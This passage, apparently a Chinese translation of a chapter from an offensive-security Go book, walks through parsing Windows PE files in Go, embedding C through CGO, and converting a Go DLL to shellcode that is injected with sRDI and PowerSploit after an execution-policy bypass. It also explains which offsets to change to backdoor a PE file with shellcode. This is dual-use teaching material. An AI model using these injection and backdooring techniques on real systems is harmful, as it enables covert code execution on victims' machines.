- 你可以使用名为 Frida（`https://www.frida.re/`）的项目，把 Google Chrome V8 JavaScript 引擎注入受害进程。它在移动安全从业者和开发者中拥有大量拥趸：可以用它来进行运行时分析、进程内调试和插桩。你也可以在 Windows 等其他操作系统上使用 Frida。编写你自己的 Go 代码，把 Frida 注入受害进程，并使用 Frida 在同一进程内运行 JavaScript。熟悉 Frida 的工作方式需要做一些研究，但我们保证这非常值得。

## 可移植可执行文件

有时我们需要一个载体来投递恶意代码。例如，这可能是一个新生成的可执行文件（通过现有代码中的漏洞投递），也可能是系统上已经存在、被我们修改过的可执行文件。如果想修改现有的可执行文件，就需要了解 Windows 可移植可执行文件（PE）二进制数据格式的结构，因为它规定了如何构造可执行文件，以及可执行文件具备哪些能力。在本节中，我们会介绍 PE 数据结构和 Go 的 PE 包，并构建一个 PE 二进制解析器，你可以用它来浏览 PE 二进制的结构。

### 了解 PE 文件格式

首先来讨论 PE 数据结构的格式。Windows PE 文件格式是一种数据结构，最常见的表现形式是可执行文件、目标代码或 DLL。PE 格式还维护着对 PE 二进制文件在操作系统初始加载期间所用的全部资源的引用，包括：按序号维护导出函数的导出地址表（export address table，EAT）、按名称维护导出函数的导出名称表、导入地址表（import address table，IAT）、导入名称表、线程本地存储和资源管理等结构。PE 格式规范可以在 `https://docs.microsoft.com/en-us/windows/win32/debug/pe-format/` 找到。图 12-6 展示了 PE 数据结构，即 Windows 二进制文件的可视化表示。

![图 12-6](images/12-6.png)

*图 12-6：Windows PE 文件格式*

在构建 PE 解析器的过程中，我们会自上而下地审视其中的每一部分。

### 编写 PE 解析器

在接下来的各节中，我们将编写分析 Windows 二进制可执行文件中各个 PE 部分所需的解析器组件。作为示例，我们将使用位于 `https://telegram.org` 的 Telegram 即时通讯应用的二进制文件所对应的 PE 格式，因为这个应用比常被用烂的 putty SSH 二进制示例更复杂一些，而且是以 PE 格式分发的。你几乎可以使用任何 Windows 二进制可执行文件，我们也鼓励你研究其他文件。

#### 加载 PE 二进制文件与文件 I/O

在清单 12-14 中，我们首先使用 Go 的 PE 包为进一步解析 Telegram 二进制文件做好准备。编写这个解析器时创建的全部代码，都可以放在同一个文件的 `main()` 函数中。

```go
import (
	❶ "debug/pe"
	"encoding/binary"
	"fmt"
	"io"
	"log"
	"os"
)

func main() {
	❷ f, err := os.Open("Telegram.exe")
	check(err)
	❸ pefile, err := pe.NewFile(f)
	check(err)
	defer f.Close()
	defer pefile.Close()
```

*清单 12-14：PE 二进制文件的文件 I/O（[/ch-12/peParser/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/peParser/main.go)）*

在查看各个 PE 结构组件之前，我们需要使用 Go 的 PE 包搭好初始的导入 ❶ 和文件 I/O 的框架。我们分别使用 `os.Open()` ❷ 和 `pe.NewFile()` ❸ 来创建文件句柄和 PE 文件对象。这是必要的，因为我们打算用 Reader 对象（例如文件或二进制读取器）来解析 PE 文件内容。

#### 解析 DOS Header 和 DOS Stub

图 12-6 所示的自上而下的 PE 数据结构，第一部分是 DOS Header。下面这个独特的值始终存在于任何基于 Windows DOS 的可执行二进制文件中：`0x4D 0x5A`（即 ASCII 中的 `MZ`），它恰如其分地声明该文件是 Windows 可执行文件。所有 PE 文件中还普遍存在另一个值，位于偏移量 `0x3C` 处。该偏移量处的值指向另一个偏移量，那里存放着 PE 文件的签名：`0x50 0x45 0x00 0x00`（即 ASCII 中的 `PE`），同样恰如其分。

紧随其后的头部是 DOS Stub，它总是提供 `This program cannot be run in DOS mode` 对应的十六进制值；例外情况是编译器的 `/STUB` 链接器选项提供了任意字符串值。如果用你喜欢的十六进制编辑器打开 Telegram 应用，它应该与图 12-7 类似，上述这些值都存在。

![图 12-7](images/12-7.png)

*图 12-7：典型的 PE 二进制格式文件头*

到目前为止，我们描述了 DOS Header 和 Stub，同时也通过十六进制编辑器查看了它们的十六进制表示。现在，来看看如何用 Go 代码解析这些相同的值，如清单 12-15 所示。

```go
	dosHeader := make([]byte, 96)
	sizeOffset := make([]byte, 4)
	// Dec to Ascii (searching for MZ)
	_, err = f.Read(dosHeader) ❶
	check(err)
	fmt.Println("[-----DOS Header / Stub-----]")
	fmt.Printf("[+] Magic Value: %s%s\n", string(dosHeader[0]), string(dosHeader[1])) ❷
	// Validate PE+0+0 (Valid PE format)
	pe_sig_offset := int64(binary.LittleEndian.Uint32(dosHeader[0x3c:])) ❸
	f.ReadAt(sizeOffset[:], pe_sig_offset) ❹
	fmt.Println("[-----Signature Header-----]")
	fmt.Printf("[+] LFANEW Value: %s\n", string(sizeOffset))
/* OUTPUT
[-----DOS Header / Stub-----]
[+] Magic Value: MZ
[-----Signature Header-----]
[+] LFANEW Value: PE
*/
```

*清单 12-15：解析 DOS Header 和 Stub 的值（[/ch-12/peParser/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/peParser/main.go)）*

从文件开头起，我们使用 Go 的文件 Reader ❶ 实例向后读取 96 字节，以确认初始的二进制签名 ❷。回想一下，前两个字节给出的是 ASCII 值 `MZ`。PE 包提供了一些便利对象，帮助把 PE 数据结构整理成更容易使用的形式。不过，要做到这一点，仍然需要手动的二进制读取器和按位运算功能。我们对 `0x3c` 处引用的偏移值 ❸ 执行二进制读取，然后精确地读取 4 个字节 ❹，它们由值 `0x50 0x45`（PE）以及后面的 2 个 `0x00` 字节组成。

#### 解析 COFF File Header

沿着 PE 文件结构继续往下，紧跟在 DOS Stub 之后的是 COFF File Header。我们用清单 12-16 中的代码来解析 COFF File Header，然后讨论它一些更有意思的属性。

```go
	// Create the reader and read COFF Header
	❶ sr := io.NewSectionReader(f, 0, 1<<63-1)
	❷ _, err = sr.Seek(pe_sig_offset+4, os.SEEK_SET)
	check(err)
	❸ binary.Read(sr, binary.LittleEndian, &pefile.FileHeader)
```

*清单 12-16：解析 COFF File Header（[/ch-12/peParser/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/peParser/main.go)）*

我们创建了一个新的 `SectionReader` ❶，它从文件开头的位置 0 开始，一直读到 int64 的最大值。然后 `sr.Seek()` 函数 ❷ 重置读取位置，使其紧接在 PE 签名偏移量和签名值之后开始读取（回想一下字面值 PE + 0x00 + 0x00）。最后，我们执行二进制读取 ❸，把这些字节编码到 `pefile` 对象的 `FileHeader` 结构体中。回想一下，`pefile` 是我们之前调用 `pe.NewFile()` 时创建的。

Go 文档用清单 12-17 中定义的结构体定义了 `type FileHeader`。这个结构体与 Microsoft 文档记载的 PE COFF File Header 格式（定义在 `https://docs.microsoft.com/en-us/windows/win32/debug/pe-format#coff-file-header-object-and-image`）非常吻合。

```go
type FileHeader struct {
	Machine              uint16
	NumberOfSections     uint16
	TimeDateStamp        uint32
	PointerToSymbolTable uint32
	NumberOfSymbols      uint32
	SizeOfOptionalHeader uint16
	Characteristics      uint16
}
```

*清单 12-17：Go PE 包中原生的 PE File Header 结构体*

这个结构体中，除 `Machine` 值（也就是 PE 的目标系统架构）之外，唯一需要注意的是 `NumberOfSections` 属性。该属性包含 Section Table 中定义的节（section）的数量，Section Table 紧跟在这些头部之后。如果打算通过添加新节来给 PE 文件植入后门，就需要更新 `NumberOfSections` 的值。不过，其他策略可能不需要更新该值，例如在其他可执行节（如 CODE、.text 等）中搜索连续未使用的 0x00 或 0xCC 值（一种定位可用于植入 shellcode 的内存区域的方法），因为节的数量保持不变。

最后，可以用下面的打印语句输出 COFF File Header 中一些更有意思的值（清单 12-18）。

```go
	// Print File Header
	fmt.Println("[-----COFF File Header-----]")
	fmt.Printf("[+] Machine Architecture: %#x\n", pefile.FileHeader.Machine)
	fmt.Printf("[+] Number of Sections: %#x\n", pefile.FileHeader.NumberOfSections)
	fmt.Printf("[+] Size of Optional Header: %#x\n", pefile.FileHeader.SizeOfOptionalHeader)
	// Print section names
	fmt.Println("[-----Section Offsets-----]")
	fmt.Printf("[+] Number of Sections Field Offset: %#x\n", pe_sig_offset+6) ❶
	// this is the end of the Signature header (0x7c) + coff (20bytes) + oh32 (224bytes)
	fmt.Printf("[+] Section Table Offset: %#x\n", pe_sig_offset+0xF8)
/* OUTPUT
[-----COFF File Header-----]
[+] Machine Architecture: 0x14c ❷
[+] Number of Sections: 0x8 ❸
[+] Size of Optional Header: 0xe0 ❹
[-----Section Offsets-----]
[+] Number of Sections Field Offset: 0x15e ❺
[+] Section Table Offset: 0x250 ❻
*/
```

*清单 12-18：把 COFF File Header 的值写到终端输出（[/ch-12/peParser/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/peParser/main.go)）*

可以通过计算 PE 签名的偏移量 + 4 字节 + 2 字节（也就是加上 6 个字节）来定位 `NumberOfSections` 的值。我们的代码中已经定义了 `pe_sig_offset`，所以只需在该值上加 6 个字节 ❶。我们会在审视 Section Table 结构时更详细地讨论节。

生成的输出描述了 `Machine Architecture` ❷ 的值为 0x14c，即 `IMAGE_FILE_MACHINE_I386`，详见 `https://docs.microsoft.com/en-us/windows/win32/debug/pe-format#machine-types`。节的数量 ❸ 是 0x8，表明 Section Table 中存在八个条目。Optional Header（接下来会讨论）的长度因架构而异：这里的值是 0xe0（十进制 224），对应 32 位系统 ❹。最后两项可以算作更方便的输出。具体来说，`Sections Field Offset` ❺ 给出节数量字段的偏移量，`Section Table Offset` ❻ 则给出 Section Table 所在位置的偏移量。例如，如果要添加 shellcode，这两个偏移量值都需要修改。

#### 解析 Optional Header

PE 文件结构中的下一个头部是 Optional Header。可执行的二进制映像会有一个 Optional Header，它向加载器提供重要数据，加载器负责把可执行文件加载到虚拟内存中。该头部包含大量数据，因此我们只介绍其中几项，帮助你熟悉如何浏览这个结构。

首先，我们需要根据架构对相应的字节长度执行二进制读取，如清单 12-19 所述。如果要编写更全面的代码，就需要全程检查架构（例如 x86 与 x86_64），以便使用恰当的 PE 数据结构。

```go
	// Get size of OptionalHeader
	❶ var sizeofOptionalHeader32 = uint16(binary.Size(pe.OptionalHeader32{}))
	❷ var sizeofOptionalHeader64 = uint16(binary.Size(pe.OptionalHeader64{}))
	❸ var oh32 pe.OptionalHeader32
	❹ var oh64 pe.OptionalHeader64

	// Read OptionalHeader
	switch pefile.FileHeader.SizeOfOptionalHeader {
	case sizeofOptionalHeader32:
		❺ binary.Read(sr, binary.LittleEndian, &oh32)
	case sizeofOptionalHeader64:
		binary.Read(sr, binary.LittleEndian, &oh64)
	}
```

*清单 12-19：读取 Optional Header 的字节（[/ch-12/peParser/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/peParser/main.go)）*

在这段代码中，我们初始化了两个变量 `sizeOfOptionalHeader32` ❶ 和 `sizeOfOptionalHeader64` ❷，它们的值分别为 224 字节和 240 字节。这是一个 x86 二进制文件，所以代码中会用到前一个变量。紧跟在变量声明之后的，是对 `pe.OptionalHeader32` ❸ 和 `pe.OptionalHeader64` ❹ 接口的初始化（译注：原文如此；这两个实际是结构体类型，而不是接口），它们将保存 `OptionalHeader` 数据。最后，我们执行二进制读取 ❺，并把它编码到相应的数据结构中：对于 32 位二进制文件，就是 `oh32`。

下面来介绍 Optional Header 中一些更值得注意的项。相应的打印语句和随后的输出见清单 12-20。

```go
	// Print Optional Header
	fmt.Println("[-----Optional Header-----]")
	fmt.Printf("[+] Entry Point: %#x\n", oh32.AddressOfEntryPoint)
	fmt.Printf("[+] ImageBase: %#x\n", oh32.ImageBase)
	fmt.Printf("[+] Size of Image: %#x\n", oh32.SizeOfImage)
	fmt.Printf("[+] Sections Alignment: %#x\n", oh32.SectionAlignment)
	fmt.Printf("[+] File Alignment: %#x\n", oh32.FileAlignment)
	fmt.Printf("[+] Characteristics: %#x\n", pefile.FileHeader.Characteristics)
	fmt.Printf("[+] Size of Headers: %#x\n", oh32.SizeOfHeaders)
	fmt.Printf("[+] Checksum: %#x\n", oh32.CheckSum)
	fmt.Printf("[+] Machine: %#x\n", pefile.FileHeader.Machine)
	fmt.Printf("[+] Subsystem: %#x\n", oh32.Subsystem)
	fmt.Printf("[+] DLLCharacteristics: %#x\n", oh32.DllCharacteristics)
/* OUTPUT
[-----Optional Header-----]
[+] Entry Point: 0x169e682 ❶
[+] ImageBase: 0x400000 ❷
[+] Size of Image: 0x3172000 ❸
[+] Sections Alignment: 0x1000 ❹
[+] File Alignment: 0x200 ❺
[+] Characteristics: 0x102
[+] Size of Headers: 0x400
[+] Checksum: 0x2e41078
[+] Machine: 0x14c
[+] Subsystem: 0x2
[+] DLLCharacteristics: 0x8140
*/
```

*清单 12-20：把 Optional Header 的值写到终端输出（[/ch-12/peParser/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/peParser/main.go)）*

假设目标是给 PE 文件植入后门，你需要同时知道 `ImageBase` ❷ 和 `Entry Point` ❶，这样才能劫持执行流并在内存中跳转到 shellcode 所在的位置，或者跳转到由 Section Table 条目数所定义的新节。`ImageBase` 是映像加载到内存后第一个字节的地址，而 `Entry Point` 是可执行代码相对于 `ImageBase` 的地址。`Size of Image` ❸ 是映像加载到内存后的完整实际大小。如果映像大小增加，这个值就需要相应调整，例如你添加了一个包含 shellcode 的新节时就会出现这种情况。

`Sections Alignment` ❹ 给出节加载到内存时的字节对齐方式：0x1000 是相当标准的值。`File Alignment` ❺ 给出节在原始磁盘上的字节对齐方式：0x200（512K）也是常见的值。（译注：0x200 即 512 字节，原书写作 512K。）要得到能正常工作的代码，你需要修改这些值；如果打算全部手动完成，就必须使用十六进制编辑器和调试器。

Optional Header 包含大量条目。与其逐条描述，我们建议你浏览 `https://docs.microsoft.com/en-us/windows/win32/debug/pe-format#optional-header-windows-specific-fields-image-only` 上的文档，以全面了解每个条目。

#### 解析 Data Directory

运行时，Windows 可执行文件必须知道一些重要信息，例如如何使用被链接的 DLL，或者如何让其他应用进程使用该可执行文件所提供的资源。二进制文件还需要管理一些细粒度的数据，例如线程存储。这就是 Data Directory 的主要功能。

Data Directory 是 Optional Header 的最后 128 字节，专门与二进制映像相关。我们用它来维护一张引用表，表中包含每个目录指向数据位置的偏移地址以及数据的大小。WINNT.H 头文件中恰好定义了 16 个目录条目，WINNT.H 是 Windows 的一个核心头文件，定义了整个 Windows 操作系统中要用到的各种数据类型和常量。

请注意，并非所有目录都在使用，因为有些目录被 Microsoft 保留或尚未实现。数据目录的完整列表及其预期用途的详细信息，可以在 `https://docs.microsoft.com/en-us/windows/win32/debug/pe-format#optional-header-data-directories-image-only` 查阅。同样，每个目录都关联着大量信息，因此我们建议你花些时间认真研究，熟悉它们的结构。

我们用清单 12-21 中的代码来探索 Data Directory 中的几个目录条目。

```go
	// Print Data Directory
	fmt.Println("[-----Data Directory-----]")
	var winnt_datadirs = []string{ ❶
		"IMAGE_DIRECTORY_ENTRY_EXPORT",
		"IMAGE_DIRECTORY_ENTRY_IMPORT",
		"IMAGE_DIRECTORY_ENTRY_RESOURCE",
		"IMAGE_DIRECTORY_ENTRY_EXCEPTION",
		"IMAGE_DIRECTORY_ENTRY_SECURITY",
		"IMAGE_DIRECTORY_ENTRY_BASERELOC",
		"IMAGE_DIRECTORY_ENTRY_DEBUG",
		"IMAGE_DIRECTORY_ENTRY_COPYRIGHT",
		"IMAGE_DIRECTORY_ENTRY_GLOBALPTR",
		"IMAGE_DIRECTORY_ENTRY_TLS",
		"IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG",
		"IMAGE_DIRECTORY_ENTRY_BOUND_IMPORT",
		"IMAGE_DIRECTORY_ENTRY_IAT",
		"IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT",
		"IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR",
		"IMAGE_NUMBEROF_DIRECTORY_ENTRIES",
	}
	for idx, directory := range oh32.DataDirectory { ❷
		fmt.Printf("[!] Data Directory: %s\n", winnt_datadirs[idx])
		fmt.Printf("[+] Image Virtual Address: %#x\n", directory.VirtualAddress)
		fmt.Printf("[+] Image Size: %#x\n", directory.Size)
	}
/* OUTPUT
[-----Data Directory-----]
[!] Data Directory: IMAGE_DIRECTORY_ENTRY_EXPORT ❸
[+] Image Virtual Address: 0x2a7b6b0 ❹
[+] Image Size: 0x116c ❺
[!] Data Directory: IMAGE_DIRECTORY_ENTRY_IMPORT ❻
[+] Image Virtual Address: 0x2a7c81c
[+] Image Size: 0x12c
--snip--
*/
```

*清单 12-21：解析 Data Directory 的地址偏移量和大小（[/ch-12/peParser/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/peParser/main.go)）*

Data Directory 列表 ❶ 由 Microsoft 静态定义，这意味着各个目录的名称按固定顺序保存在一个一致排序的列表中，因此它们被视为常量。我们使用切片变量 `winnt_datadirs` 来存储各个目录条目，这样就可以把名称与索引位置对应起来。具体来说，Go 的 PE 包把 Data Directory 实现为结构体对象，因此我们需要遍历每个条目，提取各个目录条目及其各自的地址偏移量和大小属性。`for` 循环的索引从 0 开始，所以我们只需按其索引位置输出对应的切片条目 ❷。

输出到标准输出的目录条目是 `IMAGE_DIRECTORY_ENTRY_EXPORT` ❸（即 EAT）和 `IMAGE_DIRECTORY_ENTRY_IMPORT` ❻（即 IAT）。这两个目录分别维护着一张与正在运行的 Windows 可执行文件相关的导出函数表和导入函数表。进一步查看 `IMAGE_DIRECTORY_ENTRY_EXPORT`，你会看到包含实际表数据偏移量的虚拟地址 ❹，以及其中所含数据的大小 ❺。

#### 解析 Section Table

Section Table 是最后一个 PE 字节结构，紧跟在 Optional Header 之后。它包含 Windows 可执行二进制文件中每个相关节的详细信息，例如可执行代码和已初始化数据的位置偏移量。条目数与 COFF File Header 中定义的 `NumberOfSections` 相匹配。可以在 PE 签名偏移量 + 0xF8 处找到 Section Table。我们在十六进制编辑器中看看这一部分（图 12-8）。

![图 12-8](images/12-8.png)

*图 12-8：使用十六进制编辑器观察到的 Section Table*

这个 Section Table 以 `.text` 开头，但也可能以 CODE 节开头，具体取决于编译该二进制文件的编译器。`.text`（或 CODE）节包含可执行代码，而下一个节 `.rodata` 包含只读的常量数据。`.rdata` 节包含资源数据，`.data` 节包含已初始化数据。每个节的长度至少为 40 字节。

可以在 COFF File Header 中访问 Section Table。也可以使用清单 12-22 中的代码单独访问每个节。

```go
	s := pefile.Section(".text")
	fmt.Printf("%v", *s)
/* Output
{{.text 25509328 4096 25509376 1024 0 0 0 0 1610612768} [] 0xc0000643c0 0xc0000643c0}
*/
```

*清单 12-22：解析 Section Table 中的某个特定节（[/ch-12/peParser/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/peParser/main.go)）*

另一种做法是遍历整个 Section Table，如清单 12-23 所示。

```go
	fmt.Println("[-----Section Table-----]")
	for _, section := range pefile.Sections { ❶
		fmt.Println("[+] --------------------")
		fmt.Printf("[+] Section Name: %s\n", section.Name)
		fmt.Printf("[+] Section Characteristics: %#x\n", section.Characteristics)
		fmt.Printf("[+] Section Virtual Size: %#x\n", section.VirtualSize)
		fmt.Printf("[+] Section Virtual Offset: %#x\n", section.VirtualAddress)
		fmt.Printf("[+] Section Raw Size: %#x\n", section.Size)
		fmt.Printf("[+] Section Raw Offset to Data: %#x\n", section.Offset)
		fmt.Printf("[+] Section Append Offset (Next Section): %#x\n", section.Offset+section.Size)
	}
/* OUTPUT
[-----Section Table-----]
[+] --------------------
[+] Section Name: .text ❷
[+] Section Characteristics: 0x60000020 ❸
[+] Section Virtual Size: 0x1853dd0 ❹
[+] Section Virtual Offset: 0x1000 ❺
[+] Section Raw Size: 0x1853e00 ❻
[+] Section Raw Offset to Data: 0x400 ❼
[+] Section Append Offset (Next Section): 0x1854200 ❽
[+] --------------------
[+] Section Name: .rodata
[+] Section Characteristics: 0x60000020
[+] Section Virtual Size: 0x1b00
[+] Section Virtual Offset: 0x1855000
[+] Section Raw Size: 0x1c00
[+] Section Raw Offset to Data: 0x1854200
[+] Section Append Offset (Next Section): 0x1855e00
--snip--
*/
```

*清单 12-23：解析 Section Table 中的所有节（[/ch-12/peParser/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-12/peParser/main.go)）*

这里，我们遍历 Section Table ❶ 中的所有节，并把名称 ❷、虚拟大小 ❹、虚拟地址 ❺、原始大小 ❻ 和原始偏移量 ❼ 写到标准输出。此外，我们还计算了下一个 40 字节的偏移地址 ❽，以备想要追加新节时使用。characteristics 值 ❸ 描述了该节作为二进制文件一部分时的行为方式。例如，`.text` 节给出的值是 0x60000020。参考 `https://docs.microsoft.com/en-us/windows/win32/debug/pe-format#section-flags` 上相关的 Section Flags 数据（表 12-2），可以看到这个值由三个独立的属性组成。

表 12-2：Section Flags 的特征

| 标志 | 值 | 描述 |
| --- | --- | --- |
| IMAGE_SCN_CNT_CODE | 0x00000020 | 该节包含可执行代码。 |
| IMAGE_SCN_MEM_EXECUTE | 0x20000000 | 该节可以作为代码执行。 |
| IMAGE_SCN_MEM_READ | 0x40000000 | 该节可以被读取。 |

第一个值 0x00000020（`IMAGE_SCN_CNT_CODE`）表示该节包含可执行代码。第二个值 0x20000000（`IMAGE_SCN_MEM_EXECUTE`）表示该节可以作为代码执行。最后，第三个值 0x40000000（`IMAGE_SCN_MEM_READ`）允许读取该节。因此，把这些值加在一起，得到 0x60000020。如果要添加新节，请记住需要用合适的值更新所有这些属性。

至此，我们对 PE 文件数据结构的讨论就结束了。我们知道这只是一个简短的概述，每一部分都可以单独写成一章。不过，这些内容应该足以让你把 Go 当作浏览任意数据结构的手段。PE 数据结构相当复杂，值得花时间和精力去熟悉它的所有组成部分。

### 附加练习

利用你刚刚学到的 PE 文件数据结构知识，并加以扩展。下面是一些有助于巩固理解的附加想法，同时也让你有机会进一步探索 Go 的 PE 包：

- 获取各种 Windows 二进制文件，使用十六进制编辑器和调试器探索各种偏移值。找出不同二进制文件之间的差异，例如它们的节数。用本章构建的解析器来探索并验证你的手动观察结果。
- 探索 PE 文件结构中的新领域，例如 EAT 和 IAT。然后重新构建解析器，使其支持 DLL 的导航。
- 向现有的 PE 文件添加一个新节，放入你闪亮的新 shellcode。更新整个节，包括正确的节数量、入口点以及原始值和虚拟值。然后全部重做一遍，但这次不添加新节，而是使用现有的节并创建一个代码洞（code cave）。
- 我们没有讨论的一个话题是，如何处理已经过代码加壳的 PE 文件，无论是使用 UPX 之类的常见加壳器，还是更冷门的加壳器。找一个已加壳的二进制文件，弄清它是如何被加壳的、使用了什么加壳器，然后研究用于脱壳的恰当技术。

## 在 Go 中使用 C

访问 Windows API 的另一种方法是借助 C。直接使用 C，你可以利用只有 C 才有的现成库，创建 DLL（仅靠 Go 无法做到），或者只是调用 Windows API。在本节中，我们首先安装并配置一个与 Go 兼容的 C 工具链。然后看几个例子，了解如何在 Go 程序中使用 C 代码，以及如何在 C 程序中包含 Go 代码。

### 安装 C Windows 工具链

要编译同时包含 Go 和 C 的程序，你需要一个合适的 C 工具链来构建其中的 C 代码部分。在 Linux 和 macOS 上，可以用包管理器安装 GNU 编译器集合（GCC）。在 Windows 上，安装和配置工具链要复杂一些，如果不熟悉众多的选项，可能会让人沮丧。我们发现的最佳选择是使用 MSYS2，它打包了 MinGW-w64，这是一个为在 Windows 上支持 GCC 工具链而创建的项目。从 `https://www.msys2.org/` 下载并安装它，然后按照该页面上的说明安装你的 C 工具链。另外，记得把编译器添加到 `PATH` 变量中。

### 使用 C 和 Windows API 创建消息框

现在 C 工具链已经配置并安装好了，来看一个利用嵌入式 C 代码的简单 Go 程序。清单 12-24 中的 C 代码使用 Windows API 创建了一个消息框，让我们直观地看到所使用的 Windows API。

```go
package main

❶ /*
#include <stdio.h>
#include <windows.h>

❷ void box()
{
	MessageBox(0, "Is Go the best?", "C GO GO", 0x00000004L);
}
*/
❸ import "C"

func main() {
	❹ C.box()
}
```

*清单 12-24：在 Go 中使用 C（/ch-12/messagebox/main.go）*

C 代码可以通过外部文件的 include 语句 ❶ 提供，也可以直接嵌入 Go 文件。这里两种方法都用到了。要把 C 代码嵌入 Go 文件，我们使用注释，并在其中定义一个创建 `MessageBox` 的函数 ❷。Go 支持用注释来设置许多编译期选项，包括编译 C 代码。在注释的结束标记之后，我们立即使用 `import "C"` 告诉 Go 编译器使用 CGO，这个包允许 Go 编译器在构建时链接原生 C 代码 ❸。现在，在 Go 代码中就可以调用用 C 定义的函数了，我们调用 `C.box()` 函数 ❹，它会执行 C 代码体中定义的函数。

使用 `go build` 构建示例代码。执行时，你应该会得到一个消息框。

> **注意**：虽然 CGO 包非常方便，让你既能从 Go 代码调用 C 库，也能从 C 代码调用 Go 库，但使用它会让你失去 Go 的内存管理器和垃圾回收。如果想享受 Go 内存管理器的好处，应该在 Go 中分配内存，然后把它传给 C。否则，Go 的内存管理器不会知道你用 C 内存管理器所做的分配，这些分配也不会被释放，除非你调用 C 原生的 `free()` 方法。不正确地释放内存可能会对你的 Go 代码产生不利影响。最后，就像在 Go 中打开文件句柄一样，在 Go 函数中使用 `defer` 来确保 Go 所引用的所有 C 内存都被回收。

### 把 Go 构建进 C

就像可以把 C 代码嵌入 Go 程序一样，我们也可以把 Go 代码嵌入 C 程序。这很有用，因为在撰写本书时，Go 编译器还不能把我们的程序构建成 DLL。这意味着，仅靠 Go 无法构建诸如反射式 DLL 注入载荷（就像我们在本章前面创建的那种）之类的工具。

不过，我们可以把 Go 代码构建成 C 归档文件，再用 C 把该归档文件构建成 DLL。在本节中，我们将通过把 Go 代码转换成 C 归档文件来构建 DLL。然后，使用现有工具把该 DLL 转换成 shellcode，这样就可以在内存中注入并执行它。我们从 Go 代码（清单 12-25）开始，把它保存在名为 `main.go` 的文件中。

```go
package main

❶ import "C"
import "fmt"

❷ //export Start
❸ func Start() {
	fmt.Println("YO FROM GO")
}

❹ func main() {
}
```

*清单 12-25：Go 载荷（/ch-12/dllshellcode/main.go）*

我们导入 `C`，把 CGO 引入构建 ❶。接着，使用一条注释告诉 Go，我们想导出 C 归档文件中的一个函数 ❷。最后，定义我们想转换成 C 的函数 ❸。`main()` 函数 ❹ 可以保持为空。

要构建 C 归档文件，执行以下命令：

```bash
> go build -buildmode=c-archive
```

现在应该有两个文件了：一个名为 `dllshellcode.a` 的归档文件，以及一个名为 `dllshellcode.h` 的相关头文件。我们还不能直接使用它们。我们必须用 C 构建一个垫片（shim），并强制编译器包含 `dllshellcode.a`。一种优雅的解决方案是使用函数表。创建一个包含清单 12-26 中代码的文件，将其命名为 `scratch.c`。

```c
#include "dllshellcode.h"
void (*table[1]) = {Start};
```

*清单 12-26：保存在 `scratch.c` 文件中的函数表（/ch-12/dllshellcode/scratch.c）*

现在可以使用 GCC，通过下面的命令把 `scratch.c` 这个 C 文件构建成 DLL：

```bash
> gcc -shared -pthread -o x.dll scratch.c dllshellcode.a -lWinMM -lntdll -lWS2_32
```

为了把 DLL 转换成 shellcode，我们使用 sRDI（`https://github.com/monoxgas/sRDI/`），这是一个功能丰富的优秀工具。首先，在 Windows 上使用 Git 下载该仓库，也可以选择在 GNU/Linux 机器上下载，因为你可能会发现 GNU/Linux 更容易获得 Python 3 环境。本练习需要 Python 3，如果尚未安装，请先安装。

在 sRDI 目录下，启动 python3 shell。使用下面的代码生成导出函数的哈希：

```python
>>> from ShellCodeRDI import *
>>> HashFunctionName('Start')
1168596138
```

sRDI 工具将使用该哈希，从我们稍后生成的 shellcode 中识别出相应的函数。

接下来，我们利用 PowerShell 工具来生成并执行 shellcode。为了方便，我们将使用 PowerSploit（`https://github.com/PowerShellMafia/PowerSploit/`）中的一些工具，这是一套 PowerShell 工具集，可以用来注入 shellcode。你可以用 Git 下载它。在 `PowerSploit\CodeExecution` 目录下，启动一个新的 PowerShell shell：

```bash
c:\tools\PowerSploit\CodeExecution> powershell.exe -exec bypass
Windows PowerShell
Copyright (C) 2016 Microsoft Corporation. All rights reserved.
```

现在从 PowerSploit 和 sRDI 导入两个 PowerShell 模块：

```bash
PS C:\tools\PowerSploit\CodeExecution> Import-Module .\Invoke-Shellcode.ps1
PS C:\tools\PowerSploit\CodeExecution> cd ..\..\sRDI
PS C:\tools\sRDI> cd .\PowerShell\
PS C:\tools\sRDI\PowerShell> Import-Module .\ConvertTo-Shellcode.ps1
```

导入这两个模块后，使用 sRDI 中的 `ConvertTo-Shellcode` 从 DLL 生成 shellcode，然后把它传给 PowerSploit 中的 `Invoke-Shellcode` 来演示注入。执行之后，你应该会观察到 Go 代码在运行：

```bash
PS C:\tools\sRDI\PowerShell> Invoke-Shellcode -Shellcode (ConvertTo-Shellcode -File C:\Users\tom\Downloads\x.dll -FunctionHash 1168596138)

Injecting shellcode into the running PowerShell process!
Do you wish to carry out your evil plans?
[Y] Yes [N] No [S] Suspend [?] Help (default is "Y"): Y
YO FROM GO
```

消息 `YO FROM GO` 表明，我们已经成功地从转换成 shellcode 的 C 二进制文件内部启动了 Go 载荷。这开启了一系列的可能性。

## 总结

要讨论的内容相当多，而这仍然只是浅尝辄止。本章开头，我们简要讨论了如何阅读 Windows API 文档，让你熟悉如何把 Windows 对象对应到可用的 Go 对象，包括函数、参数、数据类型和返回值。接着，我们讨论了在与 Go 的 `syscall` 包交互时，如何使用 `uintptr` 和 `unsafe.Pointer` 执行各种必要的类型转换，以及需要避免的潜在陷阱。然后，我们通过一个进程注入的演示把所有内容串联起来，它使用各种 Go 系统调用与 Windows 进程内部交互。

在此基础上，我们讨论了 PE 文件格式的结构，然后构建了一个解析器来浏览不同的文件结构。我们演示了各种能让浏览二进制 PE 文件更方便一些的 Go 对象，并以给 PE 文件植入后门时可能值得关注的重要偏移量收尾。

最后，你构建了一套工具链，用于让 Go 与原生 C 代码互操作。我们简要讨论了 CGO 包，重点放在创建 C 代码示例，以及探索用于创建原生 Go DLL 的新工具上。

以本章为起点，扩展你学到的内容。我们敦促你不断地构建、破坏并研究各种攻击门类。Windows 的攻击面在不断演变，拥有正确的知识和工具，只会让这场对抗之旅更容易实现。
